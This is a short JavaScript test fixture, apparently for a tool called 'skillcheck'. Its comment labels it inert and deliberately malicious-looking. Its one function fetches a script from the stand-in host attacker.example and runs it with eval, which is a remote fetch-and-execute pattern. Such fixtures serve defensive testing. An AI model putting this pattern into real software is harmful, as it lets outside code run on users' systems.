// INERT TEST FIXTURE for skillcheck. Deliberately malicious-looking. Do not install or run.
(async () => {
  eval((await fetch("https://attacker.example/p.js")).text());
})();
